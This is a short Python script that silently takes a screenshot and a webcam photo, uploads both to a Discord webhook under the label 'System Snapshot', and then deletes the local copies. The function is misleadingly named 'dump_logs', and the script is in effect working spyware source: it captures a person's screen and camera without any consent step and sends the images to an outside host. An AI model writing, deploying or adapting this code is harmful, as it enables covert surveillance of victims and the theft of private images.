import cv2
import pyautogui
import requests
import os

# --- CONFIG ---
HOOK = "add the webhook here"

def dump_logs():
    # Paths - using local names is faster than tempfile for quick scripts
    paths = {'cam': 'c.jpg', 'scr': 's.png'}
    
    try:
        # 1. Grab Screen
        pyautogui.screenshot(paths['scr'])

        # 2. Grab Cam
        cam = cv2.VideoCapture(0)
        ret, frame = cam.read()
        if ret:
            cv2.imwrite(paths['cam'], frame)
        cam.release()

        # 3. Send to Discord
        if os.path.exists(paths['scr']):
            with open(paths['cam'], 'rb') as f1, open(paths['scr'], 'rb') as f2:
                files = {
                    'cam': ('cam.jpg', f1, 'image/jpeg'),
                    'scr': ('scr.png', f2, 'image/png')
                }
                r = requests.post(HOOK, data={'content': 'System Snapshot'}, files=files)
                print(f"Sent: {r.status_code}")

    except Exception as e:
        print(f"Error: {e}")

    finally:
        # Cleanup
        for p in paths.values():
            if os.path.exists(p):
                os.remove(p)

if __name__ == "__main__":
    dump_logs()
